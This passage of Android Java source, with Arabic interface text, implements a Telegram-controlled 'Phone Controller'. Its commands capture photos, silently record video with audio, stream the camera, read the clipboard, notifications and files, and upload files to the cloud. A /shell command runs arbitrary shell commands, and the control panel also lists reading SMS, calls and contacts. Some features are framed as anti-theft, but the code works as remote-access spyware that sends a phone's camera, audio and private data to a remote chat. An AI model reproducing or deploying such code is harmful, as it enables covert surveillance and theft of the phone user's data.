                    api.sendMessage(chatId, "ℹ️ الحافظة فارغة.");
                } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
            });
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    private void cmdSetClip(long chatId, String args) {
        if (args == null || args.isEmpty()) { api.sendMessage(chatId, "❌ استخدم: /copy نص للنسخ"); return; }
        final String textToCopy = args;
        try {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    ClipboardManager cm = (ClipboardManager) context.getSystemService(Context.CLIPBOARD_SERVICE);
                    cm.setPrimaryClip(ClipData.newPlainText("TgCopy", textToCopy));
                    api.sendMessage(chatId, "✅ تم نسخ: " + textToCopy);
                } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
            });
        } catch (Exception e) { api.sendMessage(chatId, "❌ خطأ: " + e.getMessage()); }
    }

    public void cleanup() {
        sosRunning = false;
        if (streamServer != null) streamServer.stopStream();
        cmdStopAlarmInternal();
        stopRecordingInternal();
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 15. لوحة التحكم متعددة الصفحات (Multi-Page Panel)    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdPanel(long chatId, String page) {
        try {
            JSONArray keyboard = new JSONArray();
            String title;
            String p = (page != null) ? page.trim().toLowerCase() : "main";

            if (p.equals("security")) {
                title = "🛡 **قسم الحماية والطوارئ:**";
                keyboard.put(makeRow(btn("🕵️ فخ المتطفل", "/intruder"), btn("🚨 Find My Phone", "/findmyphone")));
                keyboard.put(makeRow(btn("🆘 فلاش SOS", "/flashsos on"), btn("⬛ إيقاف SOS", "/flashsos off")));
                keyboard.put(makeRow(btn("👁 تفعيل مراقبة الشاشة", "/watch on"), btn("🚫 إيقاف المراقبة", "/watch off")));
                keyboard.put(makeRow(btn("🚨 إنذار", "/alarm"), btn("🔇 إيقاف الإنذار", "/stopalarm"), btn("📳 اهتزاز", "/vibrate")));
                keyboard.put(makeRow(btn("🔙 رجوع للرئيسية", "/panel main")));
            } else if (p.equals("system")) {
                title = "⚙️ **قسم النظام والملفات:**";
                keyboard.put(makeRow(btn("🔋 البطارية", "/battery"), btn("📲 المواصفات", "/info"), btn("💾 المساحة", "/storage")));
                keyboard.put(makeRow(btn("📁 الملفات", "/ls"), btn("📱 التطبيقات", "/apps"), btn("🧭 الحساسات", "/sensors")));
                keyboard.put(makeRow(btn("🔦 تشغيل كشاف", "/torch on"), btn("⬛ إطفاء كشاف", "/torch off")));
                keyboard.put(makeRow(btn("🔙 رجوع للرئيسية", "/panel main")));
            } else if (p.equals("comms")) {
                title = "📡 **قسم الشبكة والاتصالات:**";
                keyboard.put(makeRow(btn("📩 آخر SMS", "/readsms"), btn("📞 المكالمات", "/calls"), btn("📇 الأرقام", "/contacts")));
                keyboard.put(makeRow(btn("🔔 الإشعارات", "/notifs"), btn("📶 الواي فاي", "/wifi"), btn("🌐 الـ IP", "/ip")));
                keyboard.put(makeRow(btn("🎧 البلوتوث", "/bluetooth"), btn("📋 الحافظة", "/getclip")));
                keyboard.put(makeRow(btn("🔙 رجوع للرئيسية", "/panel main")));
            } else {
                title = "🎛 **مركز التحكم الرئيسي — Phone Controller**\nاختر القسم أو نفذ إجراءً سريعاً:";
                keyboard.put(makeRow(btn("📍 الموقع GPS", "/location"), btn("📸 كاميرا خلفية", "/photo"), btn("🤳 كاميرا أمامية", "/photo front")));
                keyboard.put(makeRow(btn("🎥 فيديو خلفي 10ث", "/video 10"), btn("📹 فيديو أمامي 10ث", "/video front 10")));
                keyboard.put(makeRow(btn("📡 بث مباشر (خلفي)", "/stream"), btn("⛔ إيقاف البث", "/stopstream")));
                keyboard.put(makeRow(btn("🎙 تسجيل صوت 10ث", "/record 10"), btn("🔋 البطارية", "/battery"), btn("🔔 الإشعارات", "/notifs")));
                keyboard.put(makeRow(btn("🛡 الحماية والطوارئ", "/panel security"), btn("⚙️ النظام والملفات", "/panel system")));
                keyboard.put(makeRow(btn("📡 الشبكة والاتصالات", "/panel comms")));
            }

            JSONObject markup = new JSONObject();
            markup.put("inline_keyboard", keyboard);
            api.sendMessage(chatId, title, "Markdown", markup);
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ في عرض اللوحة: " + e.getMessage());
        }
    }

    private JSONArray makeRow(JSONObject... buttons) {
        JSONArray row = new JSONArray();
        for (JSONObject b : buttons) row.put(b);
        return row;
    }

    private JSONObject btn(String text, String callbackData) throws Exception {
        JSONObject b = new JSONObject();
        b.put("text", text);
        b.put("callback_data", callbackData);
        return b;
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 16. تحويل النص إلى كلام (Text-To-Speech)             ║
    // ╚══════════════════════════════════════════════════════╝
    private TextToSpeech tts;

    private void cmdSpeak(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/say مرحبا بك في الهاتف`", "Markdown");
            return;
        }
        final String textToSpeak = args;
        try {
            AudioManager am = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
            am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);

            tts = new TextToSpeech(context, status -> {
                if (status == TextToSpeech.SUCCESS) {
                    tts.setLanguage(new Locale("ar"));
                    tts.speak(textToSpeak, TextToSpeech.QUEUE_FLUSH, null, "tts1");
                    api.sendMessage(chatId, "🗣 تم نطق النص عبر سماعة الهاتف:\n" + textToSpeak);
                } else {
                    api.sendMessage(chatId, "❌ فشل تهيئة محرك النطق.");
                }
            });
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 17. الإشعارات المسجلة (App Notifications)            ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdNotifs(long chatId, String args) {
        if (args != null && args.equalsIgnoreCase("clear")) {
            AppNotificationListener.clearNotifications();
            api.sendMessage(chatId, "🧹 تم مسح سجل الإشعارات.");
            return;
        }
        api.sendMessage(chatId, AppNotificationListener.getRecentNotifications());
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 18. وضع الرنين (صامت / اهتزاز / عام)                 ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdRingerMode(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم:\n`/ringer normal` (عام)\n`/ringer vibrate` (اهتزاز)\n`/ringer silent` (صامت)", "Markdown");
            return;
        }
        try {
            AudioManager am = (AudioManager) context.getSystemService(Context.AUDIO_SERVICE);
            String mode = args.trim().toLowerCase();
            if (mode.equals("normal") || mode.equals("عام")) {
                am.setRingerMode(AudioManager.RINGER_MODE_NORMAL);
                api.sendMessage(chatId, "🔔 تم التحويل إلى الوضع العام.");
            } else if (mode.equals("vibrate") || mode.equals("اهتزاز")) {
                am.setRingerMode(AudioManager.RINGER_MODE_VIBRATE);
                api.sendMessage(chatId, "📳 تم التحويل إلى وضع الاهتزاز.");
            } else if (mode.equals("silent") || mode.equals("صامت")) {
                am.setRingerMode(AudioManager.RINGER_MODE_SILENT);
                api.sendMessage(chatId, "🔕 تم التحويل إلى الوضع الصامت.");
            } else {
                api.sendMessage(chatId, "❓ وضع غير معروف.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ (تأكد من صلاحية عدم الإزعاج): " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 19. حالة البلوتوث والأجهزة المقترنة                  ║
    // ╚══════════════════════════════════════════════════════╝
    @SuppressWarnings("MissingPermission")
    private void cmdBluetooth(long chatId, String args) {
        try {
            android.bluetooth.BluetoothAdapter ba = android.bluetooth.BluetoothAdapter.getDefaultAdapter();
            if (ba == null) { api.sendMessage(chatId, "❌ الجهاز لا يدعم البلوتوث."); return; }
            String state = ba.isEnabled() ? "مُفعّل 🔵" : "مُطفأ ⚪";
            StringBuilder sb = new StringBuilder("📶 حالة البلوتوث: " + state + "\n\n🎧 الأجهزة المقترنة:\n");
            Set<android.bluetooth.BluetoothDevice> bonded = ba.getBondedDevices();
            if (bonded != null && !bonded.isEmpty()) {
                for (android.bluetooth.BluetoothDevice dev : bonded) {
                    sb.append("• ").append(dev.getName()).append(" (").append(dev.getAddress()).append(")\n");
                }
            } else {
                sb.append("لا توجد أجهزة مقترنة.");
            }
            api.sendMessage(chatId, sb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 20. فتح رابط في متصفح الهاتف عن بُعد                 ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdOpenUrl(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/openurl https://google.com`", "Markdown");
            return;
        }
        try {
            String url = args.trim();
            if (!url.startsWith("http://") && !url.startsWith("https://")) {
                url = "https://" + url;
            }
            Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            api.sendMessage(chatId, "🌐 تم فتح الرابط على شاشة الهاتف:\n" + url);
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 21. فخ المتطفل (صورة أمامية + خلفية + GPS)           ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdIntruder(long chatId) {
        api.sendMessage(chatId, "🕵️ جاري تفعيل فخ المتطفل (التقاط الكاميرتين + الموقع)...");
        cmdPhoto(chatId, "front");
        cmdPhoto(chatId, "back");
        cmdLocation(chatId);
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 22. وضع الطوارئ (Find My Phone)                      ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdFindMyPhone(long chatId) {
        api.sendMessage(chatId, "🚨 تفعيل وضع العثور على الهاتف (إنذار + فلاش SOS + اهتزاز + موقع)!");
        cmdAlarm(chatId);
        cmdVibrate(chatId);
        cmdLocation(chatId);
        cmdFlashSos(chatId, "on");
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 23. فلاش استغاثة متقطع (Flash SOS)                   ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdFlashSos(long chatId, String args) {
        if (args != null && args.trim().equalsIgnoreCase("off")) {
            sosRunning = false;
            try {
                CameraManager cm = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
                cm.setTorchMode(cm.getCameraIdList()[0], false);
            } catch (Exception ignored) {}
            api.sendMessage(chatId, "⬛ تم إيقاف فلاش SOS.");
            return;
        }
        if (sosRunning) { api.sendMessage(chatId, "🆘 فلاش SOS يعمل بالفعل."); return; }
        sosRunning = true;
        api.sendMessage(chatId, "🆘 تم تشغيل فلاش SOS المتقطع! للإيقاف: `/flashsos off`", "Markdown");
        new Thread(() -> {
            try {
                CameraManager cm = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
                String camId = cm.getCameraIdList()[0];
                int[] pattern = {150, 150, 150, 150, 150, 400, 450, 150, 450, 150, 450, 600};
                boolean state = true;
                while (sosRunning) {
                    for (int delay : pattern) {
                        if (!sosRunning) break;
                        cm.setTorchMode(camId, state);
                        state = !state;
                        Thread.sleep(delay);
                    }
                }
                cm.setTorchMode(camId, false);
            } catch (Exception ignored) {}
        }).start();
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 24. تنفيذ أوامر Shell مباشرة على نظام أندرويد        ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdShell(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/shell uname -a` أو `/shell ls /sdcard`", "Markdown");
            return;
        }
        try {
            java.lang.Process process = Runtime.getRuntime().exec(new String[]{"sh", "-c", args});
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            BufferedReader errReader = new BufferedReader(new InputStreamReader(process.getErrorStream()));
            StringBuilder out = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) out.append(line).append("\n");
            while ((line = errReader.readLine()) != null) out.append("⚠️ ").append(line).append("\n");
            process.waitFor();

            String result = out.toString().trim();
            if (result.isEmpty()) result = "✅ تم التنفيذ (بدون مخرجات).";
            if (result.length() > 3500) result = result.substring(0, 3500) + "\n... (مقتطع)";
            api.sendMessage(chatId, "💻 Shell:\n```\n" + result + "\n```", "Markdown");
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 25. فتح شاشة الاتصال برقم (Dial)                     ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdDial(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/dial 01012345678`", "Markdown");
            return;
        }
        try {
            Intent intent = new Intent(Intent.ACTION_DIAL, Uri.parse("tel:" + args.trim()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            api.sendMessage(chatId, "📞 تم فتح شاشة الاتصال بالرقم: " + args.trim());
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 26. قراءة حساسات الهاتف (Sensors)                    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdSensors(long chatId) {
        try {
            android.hardware.SensorManager sm = (android.hardware.SensorManager) context.getSystemService(Context.SENSOR_SERVICE);
            List<android.hardware.Sensor> sensors = sm.getSensorList(android.hardware.Sensor.TYPE_ALL);
            StringBuilder sb = new StringBuilder("🧭 الحساسات المتوفرة في الهاتف (" + sensors.size() + "):\n\n");
            for (int i = 0; i < Math.min(sensors.size(), 25); i++) {
                android.hardware.Sensor s = sensors.get(i);
                sb.append("• ").append(s.getName()).append(" (").append(s.getVendor()).append(")\n");
            }
            if (sensors.size() > 25) sb.append("\n... و ").append(sensors.size() - 25).append(" حساس آخر");
            api.sendMessage(chatId, sb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 27. تحليل مساحة التخزين (Storage Analyzer)           ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdStorage(long chatId) {
        api.sendMessage(chatId, "💾 جاري تحليل مساحة المجلدات الرئيسية...");
        try {
            File root = Environment.getExternalStorageDirectory();
            String[] folders = {"DCIM", "Download", "Pictures", "Movies", "Music", "Documents", "Android/media/com.whatsapp"};
            StringBuilder sb = new StringBuilder("💾 تحليل المساحة المستخدمة:\n\n");
            for (String fName : folders) {
                File f = new File(root, fName);
                if (f.exists()) {
                    long bytes = getFolderSize(f, 0);
                    double mb = bytes / (1024.0 * 1024.0);
                    String sizeStr = mb > 1024 ? String.format("%.2f GB", mb / 1024.0) : String.format("%.1f MB", mb);
                    sb.append("📁 ").append(fName).append(": ").append(sizeStr).append("\n");
                }
            }
            api.sendMessage(chatId, sb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    private long getFolderSize(File dir, int depth) {
        if (depth > 4) return 0;
        long size = 0;
        File[] files = dir.listFiles();
        if (files != null) {
            for (File file : files) {
                size += file.isFile() ? file.length() : getFolderSize(file, depth + 1);
            }
        }
        return size;
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 28. البحث السريع عن ملفات في الذاكرة                 ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdSearchFile(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/searchfile اسم_الملف`", "Markdown");
            return;
        }
        api.sendMessage(chatId, "🔍 جاري البحث عن: " + args + " ...");
        try {
            List<String> results = new ArrayList<>();
            searchRecursive(Environment.getExternalStorageDirectory(), args.toLowerCase(), results, 0);
            if (results.isEmpty()) {
                api.sendMessage(chatId, "❌ لم يتم العثور على ملفات مطابقة.");
            } else {
                StringBuilder sb = new StringBuilder("📄 نتائج البحث (" + results.size() + "):\n\n");
                for (String r : results) sb.append("• `").append(r).append("`\n");
                sb.append("\nلسحب أي ملف أرسل: `/pull المسار`");
                api.sendMessage(chatId, sb.toString(), "Markdown");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    private void searchRecursive(File dir, String query, List<String> results, int depth) {
        if (depth > 5 || results.size() >= 20) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (results.size() >= 20) break;
            if (f.getName().toLowerCase().contains(query)) results.add(f.getAbsolutePath());
            if (f.isDirectory() && !f.getName().startsWith(".")) searchRecursive(f, query, results, depth + 1);
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 29. تشغيل أي تطبيق على شاشة الهاتف عن بُعد           ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdLaunchApp(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/launch com.whatsapp`\n(اعرف أسماء الحزم عبر `/apps`)", "Markdown");
            return;
        }
        try {
            Intent launchIntent = context.getPackageManager().getLaunchIntentForPackage(args.trim());
            if (launchIntent != null) {
                launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                context.startActivity(launchIntent);
                api.sendMessage(chatId, "🚀 تم تشغيل التطبيق: " + args.trim());
            } else {
                api.sendMessage(chatId, "❌ التطبيق غير موجود أو لا يمكن فتحه: " + args.trim());
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 30. تفعيل/إيقاف مراقبة فتح الشاشة                    ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdWatchScreen(long chatId, String args) {
        boolean on = args == null || args.isEmpty() || args.trim().equalsIgnoreCase("on");
        guardian.setScreenAlerts(on);
        api.sendMessage(chatId, on ? "👁 تم تفعيل مراقبة فتح الشاشة! سيصلك تنبيه فوري عند فتح القفل." : "🚫 تم إيقاف مراقبة الشاشة.");
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 31. تسجيل فيديو بالخلفية مع الصوت (Camera2)          ║
    // ╚══════════════════════════════════════════════════════╝
    @SuppressWarnings("MissingPermission")
    private void cmdVideo(long chatId, String args) {
        boolean front = false;
        int duration = 10;

        if (args != null && !args.isEmpty()) {
            for (String token : args.trim().split("\\s+")) {
                if (token.equalsIgnoreCase("front") || token.contains("أمامية")) {
                    front = true;
                } else {
                    try { duration = Math.min(Math.max(Integer.parseInt(token), 3), 30); } catch (Exception ignored) {}
                }
            }
        }

        api.sendMessage(chatId, "🎥 جاري تسجيل فيديو (" + duration + " ثوانٍ) بالكاميرا " + (front ? "الأمامية 🤳..." : "الخلفية 📷..."));

        try {
            int facing = front ? CameraCharacteristics.LENS_FACING_FRONT : CameraCharacteristics.LENS_FACING_BACK;
            CameraManager cm = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
            String cameraId = null;
            for (String id : cm.getCameraIdList()) {
                CameraCharacteristics chars = cm.getCameraCharacteristics(id);
                Integer f = chars.get(CameraCharacteristics.LENS_FACING);
                if (f != null && f == facing) { cameraId = id; break; }
            }
            if (cameraId == null) cameraId = cm.getCameraIdList()[0];

            File dir = new File(context.getFilesDir(), "videos");
            dir.mkdirs();
            File videoFile = new File(dir, "vid_" + System.currentTimeMillis() + ".mp4");

            MediaRecorder recorder = new MediaRecorder();
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setVideoSource(MediaRecorder.VideoSource.SURFACE);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            recorder.setOutputFile(videoFile.getAbsolutePath());
            recorder.setVideoEncodingBitRate(1500000);
            recorder.setVideoFrameRate(24);
            recorder.setVideoSize(1280, 720);
            recorder.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            recorder.setOrientationHint(front ? 270 : 90);
            recorder.prepare();

            HandlerThread ht = new HandlerThread("VideoBg");
            ht.start();
            Handler handler = new Handler(ht.getLooper());

            final CountDownLatch openLatch = new CountDownLatch(1);
            final CameraDevice[] camHolder = {null};
            final android.view.Surface recSurface = recorder.getSurface();

            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override public void onOpened(@NonNull CameraDevice camera) {
                    camHolder[0] = camera;
                    try {
                        CaptureRequest.Builder b = camera.createCaptureRequest(CameraDevice.TEMPLATE_RECORD);
                        b.addTarget(recSurface);
                        b.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO);
                        camera.createCaptureSession(Collections.singletonList(recSurface),
                            new CameraCaptureSession.StateCallback() {
                                @Override public void onConfigured(@NonNull CameraCaptureSession session) {
                                    try {
                                        session.setRepeatingRequest(b.build(), null, handler);
                                        recorder.start();
                                    } catch (Exception e) { Log.e(TAG, "rec start err", e); }
                                    openLatch.countDown();
                                }
                                @Override public void onConfigureFailed(@NonNull CameraCaptureSession s) { openLatch.countDown(); }
                            }, handler);
                    } catch (Exception e) { openLatch.countDown(); }
                }
                @Override public void onDisconnected(@NonNull CameraDevice c) { c.close(); openLatch.countDown(); }
                @Override public void onError(@NonNull CameraDevice c, int err) { c.close(); openLatch.countDown(); }
            }, handler);

            openLatch.await(8, TimeUnit.SECONDS);
            Thread.sleep(duration * 1000L);

            try { recorder.stop(); } catch (Exception ignored) {}
            try { recorder.release(); } catch (Exception ignored) {}
            if (camHolder[0] != null) camHolder[0].close();
            ht.quitSafely();

            if (videoFile.exists() && videoFile.length() > 1000) {
                if (videoFile.length() > 20 * 1048576) {
                    api.sendMessage(chatId, "☁️ حجم الفيديو كبير، جاري رفعه للسحابة...");
                    String link = CloudUploader.uploadFile(videoFile);
                    api.sendMessage(chatId, link != null ? "🎥 رابط الفيديو:\n" + link : "⚠️ فشل رفع الفيديو.");
                } else {
                    api.sendVideo(chatId, videoFile, "🎥 فيديو (" + duration + " ثوانٍ) - " + (front ? "الأمامية" : "الخلفية"));
                }
                videoFile.delete();
            } else {
                api.sendMessage(chatId, "⚠️ فشل تسجيل الفيديو.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "❌ خطأ في الفيديو: " + e.getMessage());
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 32. الرفع السحابي المباشر (/upload)                  ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdCloudUpload(long chatId, String args) {
        if (args == null || args.isEmpty()) {
            api.sendMessage(chatId, "❌ استخدم: `/upload مسار/الملف`", "Markdown");
            return;
        }
        File f = new File(args.trim());
        if (!f.isFile()) {
            api.sendMessage(chatId, "❌ الملف غير موجود: " + args);
            return;
        }
        api.sendMessage(chatId, "☁️ جاري رفع `" + f.getName() + "` (" + String.format("%.1f MB", f.length() / 1048576.0) + ") إلى السحابة...", "Markdown");
        String link = CloudUploader.uploadFile(f);
        if (link != null) {
            api.sendMessage(chatId, "✅ تم الرفع بنجاح!\n🔗 رابط التحميل:\n" + link);
        } else {
            api.sendMessage(chatId, "❌ فشل الرفع السحابي.");
        }
    }

    // ╔══════════════════════════════════════════════════════╗
    // ║ 33. البث المباشر للفيديو (Live Video Stream)         ║
    // ╚══════════════════════════════════════════════════════╝
    private void cmdStartStream(long chatId, String args) {
        if (streamServer.isRunning()) {
            api.sendMessage(chatId, "📡 البث المباشر يعمل بالفعل!\nلإيقافه: /stopstream");
            return;
        }
        boolean front = args != null && (args.toLowerCase().contains("front") || args.contains("أمامية"));
        int port = 8080;
        streamServer.startStream(port, front);

        String localIp = "127.0.0.1";
        try {
            WifiManager wm = (WifiManager) context.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            int ipInt = wm.getConnectionInfo().getIpAddress();
            if (ipInt != 0) {
                localIp = (ipInt & 0xFF) + "." + ((ipInt >> 8) & 0xFF) + "." + ((ipInt >> 16) & 0xFF) + "." + ((ipInt >> 24) & 0xFF);
            }
        } catch (Exception ignored) {}

        String camType = front ? "الأمامية 🤳" : "الخلفية 📷";
        api.sendMessage(chatId,
                "📡 **تم تشغيل البث المباشر (" + camType + ")!**\n\n" +
                "🌐 افتح الرابط التالي في المتصفح (على نفس شبكة الواي فاي):\n" +
                "`http://" + localIp + ":" + port + "`\n\n" +
                "⛔ لإيقاف البث أرسل: /stopstream", "Markdown");
    }

    private void cmdStopStream(long chatId) {
        if (!streamServer.isRunning()) {
            api.sendMessage(chatId, "ℹ️ البث المباشر متوقف بالفعل.");
            return;
        }
        streamServer.stopStream();
        api.sendMessage(chatId, "⬛ تم إيقاف البث المباشر.");
    }
}
